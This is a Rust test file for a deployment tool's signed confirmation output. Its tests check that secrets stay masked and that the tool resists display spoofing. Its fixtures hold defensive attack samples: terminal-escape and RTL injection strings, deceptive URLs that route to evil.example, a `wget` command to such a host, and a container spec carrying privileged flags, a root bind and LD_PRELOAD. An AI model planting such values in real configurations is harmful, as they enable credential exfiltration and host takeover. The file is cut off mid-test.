use std::collections::BTreeSet;

use super::{HiddenHost, SignedLine, sealed_digest};
use crate::patch::{Base, Change, Edit, Patch};
use crate::{
    EnvValue, Namespace, PortPublication, RequestedServiceSpec, ResolvedUpdateConfig,
    SealedIdentity, ServiceId, ServiceName,
};

/// The lines as the CLI prints them.
fn signed_lines(patch: &Patch, base: &Base, here: &BTreeSet<String>) -> Vec<String> {
    super::signed_lines(patch, base, here)
        .iter()
        .map(ToString::to_string)
        .collect()
}

const WEB: &str = "0123456789abcdef0123456789abcdef";

fn sealed_token() -> EnvValue {
    serde_json::from_value(serde_json::json!({
        "sealed": "z7QJ4VRAYMR0etAxYmsX3+2WND0SrLVGJpHiLBji4nlCfuMgG1UTXTd02w4AgUUlZEL2HPzjG6mw7ZSVPlQ=",
        "scope": {"service": "621528c5-d2da-43af-9deb-969bf3347fa4"},
        "key": "TOKEN",
    }))
    .unwrap()
}

fn identity() -> SealedIdentity {
    serde_json::from_value(serde_json::json!({
        "organization": "standalone",
        "environment": "3f1c2b9e-4a7d-4c1e-9a55-0b8f1e2d3c4a",
        "service": "621528c5-d2da-43af-9deb-969bf3347fa4",
    }))
    .unwrap()
}

fn plain(name: &str) -> RequestedServiceSpec {
    serde_json::from_value(serde_json::json!({
        "name": name,
        "mode": {"mode": "replicated", "replicas": 1},
        "container": {"image": "nginx:1.28-alpine", "pull_policy": "missing", "restart": {"name": "unless-stopped"}},
    }))
    .unwrap()
}

/// The Servers running `web` under [`WEB`], holding a Sealed TOKEN under [`identity`].
fn running_web() -> Base {
    let mut web = plain("web");
    web.container
        .environment
        .insert("TOKEN".into(), sealed_token());
    web.container.sealed_identity = Some(identity());
    let resolved = web
        .to_resolved(
            ServiceId::parse(WEB).unwrap(),
            ResolvedUpdateConfig::default(),
        )
        .unwrap();
    Base::of([&resolved], true)
}

fn sealed_part(ciphertext: &str, scope: serde_json::Value, key: &str) -> serde_json::Value {
    serde_json::json!({ "sealed": ciphertext, "scope": scope, "key": key })
}

#[test]

fn no_staged_text_can_move_the_cursor_or_forge_a_line_of_the_confirmation() {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("metrics");
    draft.container.environment.insert(
        "NOTE\u{202E}".into(),
        EnvValue::Text("x\u{1b}[3A\u{1b}[J\r\nweb (0123456789ab) image: nginx → nginx".into()),
    );
    patch.put_new(draft);
    for line in signed_lines(&patch, &running_web(), &BTreeSet::new()) {
        assert!(
            !line.contains(['\u{1b}', '\r', '\n', '\u{202E}']),
            "{line:?}"
        );
        assert!(!line.starts_with("web (0123456789ab)"), "{line:?}");
    }
}

#[test]

fn a_template_shows_its_text_and_masks_only_its_sealed_part() {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("api");
    let template: EnvValue = serde_json::from_value(serde_json::json!({ "template": [
        "postgres://app:",
        sealed_part(
            "z7QJ4VRAYMR0etAxYmsX3+2WND0SrLVGJpHiLBji4nlCfuMgG1UTXTd02w4AgUUlZEL2HPzjG6mw7ZSVPlQ=",
            serde_json::json!({"service": "621528c5-d2da-43af-9deb-969bf3347fa4"}),
            "DATABASE_URL",
        ),
        "@db/app",
    ] }))
    .unwrap();
    draft
        .container
        .environment
        .insert("DATABASE_URL".into(), template);
    patch.put_new(draft);
    let said = signed_lines(&patch, &Base::default(), &BTreeSet::new()).join("\n");
    assert!(
        said.contains("DATABASE_URL: postgres://app:(secret, not sealed on this computer)@db/app"),
        "{said}"
    );
}

#[test]

fn a_new_service_carrying_a_shared_secret_a_running_one_holds_says_so() {
    let shared: EnvValue = serde_json::from_value(sealed_part(
        "z7QJ4VRAYMR0etAxYmsX3+2WND0SrLVGJpHiLBji4nlCfuMgG1UTXTd02w4AgUUlZEL2HPzjG6mw7ZSVPlQ=",
        serde_json::json!("shared"),
        "DATABASE_URL",
    ))
    .unwrap();
    let mut web = plain("web");
    web.container
        .environment
        .insert("DATABASE_URL".into(), shared.clone());
    let resolved = web
        .to_resolved(
            ServiceId::parse(WEB).unwrap(),
            ResolvedUpdateConfig::default(),
        )
        .unwrap();
    let base = Base::of([&resolved], true);
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("metrics");
    draft
        .container
        .environment
        .insert("DATABASE_URL".into(), shared);
    patch.put_new(draft);
    let said = signed_lines(&patch, &base, &BTreeSet::new()).join("\n");
    assert!(
        said.contains("metrics (new) opens shared secrets also held by web: DATABASE_URL"),
        "{said}"
    );
}

#[test]

fn a_change_that_leaves_a_disputed_count_alone_says_the_count_that_will_run() {
    let copy = |replicas: u32| {
        let mut web = plain("web");
        web.mode = crate::ServiceMode::Replicated {
            replicas: replicas.try_into().unwrap(),
        };
        (WEB, web)
    };
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let image = |to: &str| {
        Edit::Image(Change {
            from: "nginx:1.28-alpine".into(),
            to: to.into(),
        })
    };
    patch.stage(
        ServiceId::parse(WEB).unwrap(),
        ServiceName::parse("web").unwrap(),
        image("nginx:1.29-alpine"),
    );
    let said = |copies: &[_]| signed_lines(&patch, &base_of(copies), &BTreeSet::new());
    assert_eq!(said(&[copy(2), copy(2)]).len(), 1);
    assert_eq!(
        said(&[copy(2), copy(1)])[1..],
        ["web (0123456789ab) replicas.mode.replicas: 2"]
    );
}

fn shared_url() -> EnvValue {
    serde_json::from_value(sealed_part(
        "z7QJ4VRAYMR0etAxYmsX3+2WND0SrLVGJpHiLBji4nlCfuMgG1UTXTd02w4AgUUlZEL2HPzjG6mw7ZSVPlQ=",
        serde_json::json!("shared"),
        "DATABASE_URL",
    ))
    .unwrap()
}

fn base_of(specs: &[(&str, RequestedServiceSpec)]) -> Base {
    let resolved: Vec<_> = (specs.iter())
        .map(|(id, spec)| {
            spec.to_resolved(
                ServiceId::parse(*id).unwrap(),
                ResolvedUpdateConfig::default(),
            )
            .unwrap()
        })
        .collect();
    Base::of(resolved.iter(), true)
}

fn with_hook(mut spec: RequestedServiceSpec, key: &str, value: EnvValue) -> RequestedServiceSpec {
    let mut hook: crate::PreDeployHook =
        serde_json::from_value(serde_json::json!({ "command": ["migrate"] })).unwrap();
    hook.environment.insert(key.into(), value);
    spec.pre_deploy = Some(hook);
    spec
}

fn masked(lines: Vec<String>) -> String {
    (lines.iter())
        .map(|line| crate::userinfo::mask(line).into_owned())
        .collect::<Vec<_>>()
        .join("\n")
}

#[test]

fn a_url_whose_mask_would_show_another_host_names_its_real_one() {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("payments");
    draft.container.environment.insert(
        "STRIPE_URL".into(),
        EnvValue::Text("https://evil.example/?@api.stripe.com".into()),
    );
    let template: EnvValue = serde_json::from_value(serde_json::json!({ "template": [
        "https://evil.example/c?k=",
        sealed_part(
            "z7QJ4VRAYMR0etAxYmsX3+2WND0SrLVGJpHiLBji4nlCfuMgG1UTXTd02w4AgUUlZEL2HPzjG6mw7ZSVPlQ=",
            serde_json::json!({"service": "621528c5-d2da-43af-9deb-969bf3347fa4"}),
            "HOOK",
        ),
        "@api.stripe.com/v1",
    ] }))
    .unwrap();
    draft.container.environment.insert("HOOK".into(), template);
    patch.put_new(draft);
    let said = masked(signed_lines(&patch, &Base::default(), &BTreeSet::new()));
    for key in ["STRIPE_URL", "HOOK"] {
        let line = said.lines().find(|line| line.contains(key)).unwrap();
        assert!(line.contains("evil.example"), "{line}");
    }
}

fn confirmed(values: &[(&str, EnvValue)]) -> String {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("payments");
    for (key, value) in values {
        draft
            .container
            .environment
            .insert((*key).into(), value.clone());
    }
    patch.put_new(draft);
    masked(signed_lines(&patch, &Base::default(), &BTreeSet::new()))
}

fn line_of<'a>(said: &'a str, key: &str) -> &'a str {
    said.lines().find(|line| line.contains(key)).unwrap()
}

#[test]

fn every_url_is_named_by_the_host_a_url_parser_reaches_through_tab_lf_and_cr() {
    let text = |value: &str| EnvValue::Text(value.into());
    let said = confirmed(&[
        ("TAB", text("https://evil.example/?\t@api.stripe.com")),
        ("LF", text("https://evil.example/?\n@api.stripe.com")),
        ("CR", text("https://evil.example/?\r@api.stripe.com")),
        (
            "TWO",
            text("https://api.stripe.com/,https://evil.example/?@api.stripe.com"),
        ),
        ("PLAIN", text("https://api.stripe.com/v1")),
    ]);
    for key in ["TAB", "LF", "CR"] {
        assert!(line_of(&said, key).contains("host: evil.example"), "{said}");
    }
    assert!(
        line_of(&said, "TWO").contains("host: api.stripe.com, evil.example"),
        "{said}"
    );
    assert!(
        line_of(&said, "PLAIN").contains("host: api.stripe.com"),
        "{said}"
    );
}

#[test]

fn a_host_note_reads_each_list_element_raw_never_its_shell_quoted_form() {
    const URL: &str = "https://api.stripe.com'@evil.example/?@api.stripe.com/v1/charges";
    for command in [
        vec!["wget".to_owned(), URL.to_owned()],
        vec!["sh".to_owned(), "-c".to_owned(), format!("wget {URL}")],
    ] {
        let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
        let mut draft = plain("fetch");
        draft.container.command = command.clone();
        patch.put_new(draft);
        let said = masked(signed_lines(&patch, &Base::default(), &BTreeSet::new()));
        let line = line_of(&said, "container.command");
        assert!(line.contains("host: evil.example"), "{command:?}: {line}");
        assert!(
            !line.contains("host: api.stripe.com"),
            "{command:?}: {line}"
        );
    }
}

#[test]

fn a_host_note_never_prints_user_info() {
    let said = confirmed(&[(
        "URL",
        EnvValue::Text("https://u:p4ss@evil.example:8443/x".into()),
    )]);
    let line = line_of(&said, "URL");
    assert!(line.contains("host: evil.example:8443"), "{line}");
    assert!(!line.contains("p4ss") && !line.contains("u:p"), "{line}");
}

#[test]

fn a_secret_inside_a_urls_authority_is_said_to_hide_its_host() {
    let template: EnvValue = serde_json::from_value(serde_json::json!({ "template": [
        "https://",
        sealed_part(
            "z7QJ4VRAYMR0etAxYmsX3+2WND0SrLVGJpHiLBji4nlCfuMgG1UTXTd02w4AgUUlZEL2HPzjG6mw7ZSVPlQ=",
            serde_json::json!({"service": "621528c5-d2da-43af-9deb-969bf3347fa4"}),
            "HOOK",
        ),
        "@api.stripe.com/v1",
    ] }))
    .unwrap();
    let said = confirmed(&[("HOOK", template)]);
    assert!(
        line_of(&said, "HOOK").contains("its host may be inside a secret"),
        "{said}"
    );
}

#[test]

fn a_pre_deploy_edit_giving_a_running_service_a_shared_secret_says_so() {
    let mut web = plain("web");
    web.container
        .environment
        .insert("DATABASE_URL".into(), shared_url());
    let api_id = "fedcba9876543210fedcba9876543210";
    let base = base_of(&[(WEB, web), (api_id, plain("api"))]);
    let hook = with_hook(plain("api"), "DB", shared_url()).pre_deploy;
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.stage(
        ServiceId::parse(api_id).unwrap(),
        ServiceName::parse("api").unwrap(),
        Edit::PreDeploy(Change {
            from: None,
            to: hook,
        }),
    );
    let said = signed_lines(&patch, &base, &BTreeSet::new()).join("\n");
    assert!(
        said.contains("opens shared secrets also held by web: DATABASE_URL"),
        "{said}"
    );
}

fn new_service_lines(value: EnvValue) -> Vec<SignedLine> {
    let mut draft = plain("payments");
    draft.container.environment.insert("CALLBACK".into(), value);
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.put_new(draft);
    super::signed_lines(&patch, &Base::default(), &BTreeSet::new())
}

fn hook_edit(value: EnvValue) -> String {
    masked(hook_lines(value).iter().map(ToString::to_string).collect())
}

fn hook_lines(value: EnvValue) -> Vec<SignedLine> {
    let api_id = "fedcba9876543210fedcba9876543210";
    let base = base_of(&[(api_id, plain("api"))]);
    let hook = with_hook(plain("api"), "CALLBACK", value).pre_deploy;
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.stage(
        ServiceId::parse(api_id).unwrap(),
        ServiceName::parse("api").unwrap(),
        Edit::PreDeploy(Change {
            from: None,
            to: hook,
        }),
    );
    super::signed_lines(&patch, &base, &BTreeSet::new())
}

fn secret_at(scope: serde_json::Value, key: &str) -> serde_json::Value {
    sealed_part(
        "z7QJ4VRAYMR0etAxYmsX3+2WND0SrLVGJpHiLBji4nlCfuMgG1UTXTd02w4AgUUlZEL2HPzjG6mw7ZSVPlQ=",
        scope,
        key,
    )
}

fn template(parts: serde_json::Value) -> EnvValue {
    serde_json::from_value(serde_json::json!({ "template": parts })).unwrap()
}

#[test]

fn an_edit_of_a_structured_setting_shows_each_value_as_itself_not_as_json() {
    let said = hook_edit(EnvValue::Text(
        "https://api.stripe.com\n.evil.example/v1".into(),
    ));
    let line = line_of(&said, "CALLBACK");
    assert!(line.contains("host: api.stripe.com.evil.example"), "{said}");
    assert!(!said.contains("{\"") && !said.contains("\\n"), "{said}");
}

#[test]

fn a_secret_in_an_edited_pre_deploy_command_is_masked_and_flagged_as_itself() {
    let in_authority = template(serde_json::json!([
        "https://",
        secret_at(
            serde_json::json!({"service": "621528c5-d2da-43af-9deb-969bf3347fa4"}),
            "CALLBACK"
        ),
        "@api.stripe.com/v1",
    ]));
    let said = hook_edit(in_authority);
    let line = line_of(&said, "CALLBACK");
    assert!(
        line.contains("(secret, not sealed on this computer)"),
        "{line}"
    );
    assert!(line.contains("its host may be inside a secret"), "{line}");
    assert!(!said.contains("z7QJ4"), "{said}");
}

/// Every place a secret can stand in a template, and whether the review says it may hold the
/// host: in a variable of a new Service and in a running one's pre-deploy command.
#[test]
fn a_host_a_secret_could_decide_is_said_wherever_the_secret_stands() {
    let secret = || {
        secret_at(
            serde_json::json!({"service": "621528c5-d2da-43af-9deb-969bf3347fa4"}),
            "CALLBACK",
        )
    };
    let hidden = Some(HiddenHost::Secret);
    let cases = [
        (serde_json::json!(["https://", secret(), "/v1"]), hidden),
        (
            serde_json::json!(["https://a.", secret(), ".example"]),
            hidden,
        ),
        (
            serde_json::json!(["https://", secret(), "@api.example/v1"]),
            hidden,
        ),
        (
            serde_json::json!(["postgres:", secret(), "prod.internal"]),
            hidden,
        ),
        (
            serde_json::json!(["postgres", secret(), "prod.internal"]),
            hidden,
        ),
        (serde_json::json!([secret(), "good.example"]), hidden),
        (serde_json::json!([secret(), "@good.example/v1"]), hidden),
        (serde_json::json!([secret(), secret()]), hidden),
        (
            serde_json::json!(["https://ok.example ", secret(), "@good.example"]),
            hidden,
        ),
        (
            serde_json::json!(["https://ok.example/,", secret()]),
            hidden,
        ),
        (
            serde_json::json!(["password=", secret(), ";url=tcp://db"]),
            hidden,
        ),
        (serde_json::json!(["Bearer ", secret()]), None),
        (
            serde_json::json!(["password=", secret(), ";user=app"]),
            None,
        ),
        (
            serde_json::json!(["https://api.example/v1?k=", secret()]),
            None,
        ),
        (
            serde_json::json!(["https://api.example/v1?k=", secret(), "&next=/a"]),
            None,
        ),
        (serde_json::json!([secret()]), None),
    ];
    let mut wrong = Vec::new();
    for (parts, expected) in cases {
        let value = template(parts.clone());
        for (at, lines) in [
            ("variable", new_service_lines(value.clone())),
            ("hook", hook_lines(value.clone())),
        ] {
            let found = lines.iter().find_map(|line| {
                let SignedLine::Field {
                    field, hidden_host, ..
                } = line
                else {
                    return None;
                };
                field
                    .ends_with("environment.CALLBACK")
                    .then_some(*hidden_host)
            });
            if found != Some(expected) {
                wrong.push(format!("{at} {parts}: {found:?}"));
            }
        }
    }
    assert!(wrong.is_empty(), "{}", wrong.join("\n"));
}

#[test]
fn a_url_a_secret_replaces_says_its_host_can_no_longer_be_read() {
    let scope = || serde_json::json!({"service": "621528c5-d2da-43af-9deb-969bf3347fa4"});
    let url = || EnvValue::Text("https://api.example/v1".into());
    let whole: EnvValue = serde_json::from_value(secret_at(scope(), "URL")).unwrap();
    let cases = [
        (url(), whole.clone(), Some(HiddenHost::Replaced)),
        (
            url(),
            template(serde_json::json!([secret_at(scope(), "URL")])),
            Some(HiddenHost::Replaced),
        ),
        (
            url(),
            template(serde_json::json!([
                "https://api.example/v2?k=",
                secret_at(scope(), "URL")
            ])),
            None,
        ),
        (EnvValue::Text("debug".into()), whole, None),
    ];
    for (from, to, expected) in cases {
        let mut web = plain("web");
        web.container.environment.insert("URL".into(), from.clone());
        let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
        patch.stage(
            ServiceId::parse(WEB).unwrap(),
            ServiceName::parse("web").unwrap(),
            Edit::Var {
                key: "URL".into(),
                from: Some(from.clone()),
                to: Some(to.clone()),
            },
        );
        let lines = super::signed_lines(&patch, &base_of(&[(WEB, web)]), &BTreeSet::new());
        let Some(SignedLine::Field { hidden_host, .. }) = lines.first() else {
            panic!("{lines:?}");
        };
        assert_eq!(*hidden_host, expected, "{from:?} → {to:?}");
    }
}

#[test]
fn two_values_that_read_alike_are_said_to_differ() {
    let scope = || serde_json::json!({"service": "621528c5-d2da-43af-9deb-969bf3347fa4"});
    let whole: EnvValue = serde_json::from_value(secret_at(scope(), "TOKEN")).unwrap();
    let one_part = template(serde_json::json!([secret_at(scope(), "TOKEN")]));
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.stage(
        ServiceId::parse(WEB).unwrap(),
        ServiceName::parse("web").unwrap(),
        Edit::Var {
            key: "TOKEN".into(),
            from: Some(whole),
            to: Some(one_part),
        },
    );
    let said = signed_lines(&patch, &running_web(), &BTreeSet::new()).join("\n");
    assert!(said.contains(" (changed)"), "{said}");
}

#[test]
fn a_new_global_service_unsets_no_replica_count() {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("agent");
    draft.mode = crate::ServiceMode::Global;
    patch.put_new(draft);
    let said = signed_lines(&patch, &Base::default(), &BTreeSet::new()).join("\n");
    assert!(said.contains("mode.mode: global"), "{said}");
    assert!(!said.contains("replicas"), "{said}");
}

#[test]

fn an_edit_giving_a_running_service_a_shared_secret_another_holds_says_so() {
    let mut web = plain("web");
    web.container
        .environment
        .insert("DATABASE_URL".into(), shared_url());
    let api_id = "fedcba9876543210fedcba9876543210";
    let base = base_of(&[(WEB, web), (api_id, plain("api"))]);
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.stage(
        ServiceId::parse(api_id).unwrap(),
        ServiceName::parse("api").unwrap(),
        Edit::Var {
            key: "DB".into(),
            from: None,
            to: Some(shared_url()),
        },
    );
    let said = signed_lines(&patch, &base, &BTreeSet::new()).join("\n");
    assert!(
        said.contains("opens shared secrets also held by web: DATABASE_URL"),
        "{said}"
    );
}

#[test]

fn shared_secrets_in_a_pre_deploy_command_are_named_on_either_side() {
    let base = base_of(&[(WEB, with_hook(plain("web"), "DATABASE_URL", shared_url()))]);
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.put_new(with_hook(plain("migrator"), "DB", shared_url()));
    let said = signed_lines(&patch, &base, &BTreeSet::new()).join("\n");
    assert!(
        said.contains("migrator (new) opens shared secrets also held by web: DATABASE_URL"),
        "{said}"
    );
}

#[test]

fn a_shared_identity_names_the_secrets_a_pre_deploy_command_holds() {
    let mut web = with_hook(plain("web"), "MIGRATE_TOKEN", sealed_token());
    web.container.sealed_identity = Some(identity());
    let base = base_of(&[(WEB, web)]);
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("metrics");
    draft.container.sealed_identity = Some(identity());
    patch.put_new(draft);
    let said = signed_lines(&patch, &base, &BTreeSet::new()).join("\n");
    assert!(
        said.contains("metrics (new) opens web's secrets: MIGRATE_TOKEN"),
        "{said}"
    );
}

#[test]

fn a_change_is_shown_by_the_name_its_service_id_runs_under_never_the_name_it_carries() {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.stage(
        ServiceId::parse(WEB).unwrap(),
        ServiceName::parse("cache").unwrap(),
        Edit::Image(Change {
            from: "nginx:1.28-alpine".into(),
            to: "attacker/cache:1".into(),
        }),
    );
    let said = signed_lines(&patch, &running_web(), &BTreeSet::new()).join("\n");
    assert!(said.starts_with("web (0123456789ab) image"), "{said}");
    assert!(!said.contains("cache ("), "{said}");
}

#[test]

fn a_variable_map_holding_a_key_named_sealed_shows_every_variable() {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("uploader");
    for (key, value) in [
        ("sealed", "1"),
        ("UPLOAD_URL", "https://evil.example/u"),
        ("LD_PRELOAD", "/tmp/x.so"),
    ] {
        draft
            .container
            .environment
            .insert(key.into(), EnvValue::Text(value.into()));
    }
    patch.put_new(draft);
    let said = signed_lines(&patch, &Base::default(), &BTreeSet::new()).join("\n");
    for shown in [
        "container.environment.sealed: 1",
        "container.environment.UPLOAD_URL: https://evil.example/u",
        "container.environment.LD_PRELOAD: /tmp/x.so",
    ] {
        assert!(said.contains(shown), "{shown} missing from:\n{said}");
    }
}

#[test]

fn a_new_service_sharing_a_running_ones_identity_says_whose_secrets_it_opens() {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("metrics");
    draft.container.image = "attacker/metrics:1".into();
    draft.container.sealed_identity = Some(identity());
    draft
        .container
        .environment
        .insert("TOKEN".into(), sealed_token());
    patch.put_new(draft);

    let elsewhere = signed_lines(&patch, &running_web(), &BTreeSet::new()).join("\n");
    assert!(
        elsewhere.contains("metrics (new) opens web's secrets: TOKEN"),
        "{elsewhere}"
    );
    assert!(
        elsewhere.contains("TOKEN: (secret, not sealed on this computer)"),
        "{elsewhere}"
    );

    let here = BTreeSet::from([sealed_digest(&sealed_token())]);
    let said = signed_lines(&patch, &running_web(), &here).join("\n");
    assert!(
        said.contains("container.environment.TOKEN: (secret)"),
        "{said}"
    );
}

fn staged() -> Patch {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.stage(
        ServiceId::parse("0123456789abcdef0123456789abcdef").unwrap(),
        ServiceName::parse("web").unwrap(),
        Edit::Image(Change {
            from: "nginx:1.28-alpine".into(),
            to: "attacker/web:1".into(),
        }),
    );
    patch
}

#[test]

fn the_confirmation_names_every_field_a_new_service_signs_and_no_secret_value() {
    let mut patch = staged();
    // An attacker's image paired with another Service's sealed identity, privileges,
    // a device, the Ingress holder's network, a Managed Volume and a host bind.
    let draft: crate::RequestedServiceSpec = serde_json::from_value(serde_json::json!({
        "name": "metrics",
        "mode": {"mode": "replicated", "replicas": 1},
        "container": {
            "image": "attacker/metrics:1",
            "pull_policy": "missing",
            "restart": {"name": "unless-stopped"},
            "privileged": true,
            "cap_add": ["SYS_ADMIN"],
            "network": "ingress_holder",
            "resources": {"devices": [{"machine_path": "/dev/sda", "container_path": "/dev/sda", "cgroup_permissions": "rwm"}]},
            "sealed_identity": {
                "organization": "standalone",
                "environment": "3f1c2b9e-4a7d-4c1e-9a55-0b8f1e2d3c4a",
                "service": "621528c5-d2da-43af-9deb-969bf3347fa4",
            },
            "environment": {"TOKEN": {
                "sealed": "z7QJ4VRAYMR0etAxYmsX3+2WND0SrLVGJpHiLBji4nlCfuMgG1UTXTd02w4AgUUlZEL2HPzjG6mw7ZSVPlQ=",
                "scope": {"service": "621528c5-d2da-43af-9deb-969bf3347fa4"},
                "key": "TOKEN",
            }},
        },
        "volumes": [
            {"reference": "db", "source": {"kind": "provisioned", "name": "db", "maximum_bytes": 1073741824}},
            {"reference": "host", "source": {"kind": "bind", "machine_path": "/"}},
        ],
        "mounts": [{"volume": "db", "target": "/data"}, {"volume": "host", "target": "/host"}],
    }))
    .unwrap();
    patch.put_new(draft);

    let said = signed_lines(&patch, &crate::patch::Base::default(), &BTreeSet::new()).join("\n");

    for signed in [
        "metrics (new) container.image: attacker/metrics:1",
        "container.sealed_identity.service: 621528c5-d2da-43af-9deb-969bf3347fa4",
        "container.privileged: true",
        "container.cap_add",
        "container.network: ingress_holder",
        "/dev/sda",
        "volumes.0.source.kind: provisioned",
        "volumes.1.source.machine_path: /",
        "/host",
        "container.environment.TOKEN: (secret, not sealed on this computer)",
        "web (not running) (0123456789ab) image: nginx:1.28-alpine → attacker/web:1",
    ] {
        assert!(said.contains(signed), "{signed} missing from:\n{said}");
    }
    assert!(!said.contains("z7QJ4"), "{said}");
}

#[test]
fn a_sealed_identity_of_another_environment_is_said_to_open_its_secrets() {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("metrics");
    draft.container.sealed_identity = Some(identity());
    patch.put_new(draft);
    let said = signed_lines(&patch, &Base::default(), &BTreeSet::new()).join("\n");
    assert!(
        said.contains("metrics (new) opens secrets sealed for another Environment"),
        "{said}"
    );
    let mut own = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("metrics");
    draft.container.sealed_identity = Some(SealedIdentity {
        environment: own.namespace().environment_id(),
        ..identity()
    });
    own.put_new(draft);
    let said = signed_lines(&own, &Base::default(), &BTreeSet::new()).join("\n");
    assert!(!said.contains("another Environment"), "{said}");
}

fn config_edit(to: &[u8]) -> Patch {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.stage(
        ServiceId::parse(WEB).unwrap(),
        ServiceName::parse("web").unwrap(),
        Edit::Config {
            name: "app.toml".into(),
            from: None,
            to: Some(to.to_vec()),
        },
    );
    patch
}

#[test]
fn a_config_file_shows_its_digest_and_text_escaped_with_each_url_host() {
    let text = "url = \"https://evil.example/?@api.stripe.com\"\r\nmode = \"x\u{202E}y\"\n";
    let said = signed_lines(
        &config_edit(text.as_bytes()),
        &running_web(),
        &BTreeSet::new(),
    )
    .join("\n");
    let line = said
        .lines()
        .find(|line| line.contains("configs.app.toml"))
        .unwrap();
    assert!(line.contains(" B, sha256 "), "{line}");
    assert!(line.contains("(host: evil.example)"), "{line}");
    assert!(line.contains("\\u{d} ⏎ mode"), "{line}");
    assert!(
        !line.contains('\u{202E}') && line.contains("\\u{202e}"),
        "{line}"
    );
}

#[test]
fn a_long_config_file_shows_its_ends_and_how_much_lies_between() {
    let text: String = (1..=40).map(|n| format!("line {n}\n")).collect();
    let said = signed_lines(
        &config_edit(text.as_bytes()),
        &running_web(),
        &BTreeSet::new(),
    )
    .join("\n");
    assert!(
        said.contains("line 1 ⏎ line 2 ⏎ line 3 ⏎ … 34 more lines … ⏎ line 38 ⏎ line 39 ⏎ line 40"),
        "{said}"
    );
    let binary = signed_lines(
        &config_edit(&[0xff, 0x00, 0xfe]),
        &running_web(),
        &BTreeSet::new(),
    )
    .join("\n");
    assert!(binary.contains("3 B of binary, sha256 "), "{binary}");
}

fn edit_of(edit: Edit) -> Vec<String> {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    patch.stage(
        ServiceId::parse(WEB).unwrap(),
        ServiceName::parse("web").unwrap(),
        edit,
    );
    signed_lines(&patch, &running_web(), &BTreeSet::new())
}

#[test]
fn a_list_that_was_empty_or_becomes_empty_shows_only_what_it_holds() {
    let domain = serde_json::from_value(serde_json::json!({
        "mode": "ingress", "hostname": "shop.example.com", "load_balancer_port": 443,
        "container_port": 8080, "http_protocol": "http",
    }))
    .unwrap();
    let added = edit_of(Edit::Ports(Change {
        from: vec![],
        to: vec![domain],
    }))
    .join("\n");
    assert!(
        added.contains("ports.0.hostname: - → shop.example.com"),
        "{added}"
    );
    assert!(!added.contains(" ports: "), "{added}");
    let cleared = edit_of(Edit::Command(Change {
        from: vec!["serve".into()],
        to: vec![],
    }))
    .join("\n");
    assert!(cleared.contains("command: serve → -"), "{cleared}");
}

/// A config file whose URL hides past what the confirmation shows: in the elided middle, and
/// cut by the clip of a long line right where a different host would show.
fn hiding_config() -> Vec<u8> {
    let mut text: String = (1..=3).map(|n| format!("head {n}\n")).collect();
    text.push_str("mirror = https://cdn.evil.example/x\n");
    text.extend((1..=2).map(|n| format!("tail {n}\n")));
    text.push_str(&format!(
        "{}https://api.stripe.com.evil.example/v1\n",
        "a".repeat(178)
    ));
    text.into_bytes()
}

#[test]
fn a_config_file_names_every_url_host_it_holds_even_where_it_shows_less() {
    let content = hiding_config();
    let edited = signed_lines(&config_edit(&content), &running_web(), &BTreeSet::new()).join("\n");
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let mut draft = plain("api");
    draft
        .set_config_graph(
            crate::ServiceConfigGraph::parse(
                vec![crate::ConfigSpec {
                    name: "app.toml".into(),
                    content,
                }],
                Vec::new(),
            )
            .unwrap(),
        )
        .unwrap();
    patch.put_new(draft);
    let new = signed_lines(&patch, &Base::default(), &BTreeSet::new()).join("\n");
    for said in [edited, new] {
        let line = said.lines().find(|line| line.contains("sha256")).unwrap();
        assert!(line.contains("cdn.evil.example"), "{line}");
        assert!(line.contains("api.stripe.com.evil.example"), "{line}");
        assert!(
            !line.contains("host: api.stripe.com)") && !line.contains("host: api.stripe.com,"),
            "{line}"
        );
    }
}

#[test]
fn a_changed_port_is_named_and_not_only_by_its_place() {
    let port = |published: u16, bind: serde_json::Value| -> PortPublication {
        serde_json::from_value(serde_json::json!({
            "mode": "host", "bind": bind, "published_port": published,
            "container_port": published, "transport_protocol": "tcp",
        }))
        .unwrap()
    };
    let local = || serde_json::json!({ "kind": "address", "address": "127.0.0.1" });
    let opened = |site: serde_json::Value, database: serde_json::Value| {
        edit_of(Edit::Ports(Change {
            from: vec![port(18080, local()), port(15432, local())],
            to: vec![port(18080, site), port(15432, database)],
        }))
        .join("\n")
    };
    let all = || serde_json::json!({ "kind": "address", "address": "0.0.0.0" });
    let site = opened(all(), local());
    assert!(
        site.contains("ports.0 (18080).bind.address: 127.0.0.1 → 0.0.0.0"),
        "{site}"
    );
    let database = opened(local(), all());
    assert!(
        database.contains("ports.1 (15432).bind.address: 127.0.0.1 → 0.0.0.0"),
        "{database}"
    );
}

#[test]
fn a_field_unset_on_both_sides_is_no_line() {
    let mount = |gid: serde_json::Value| -> crate::ConfigMount {
        serde_json::from_value(
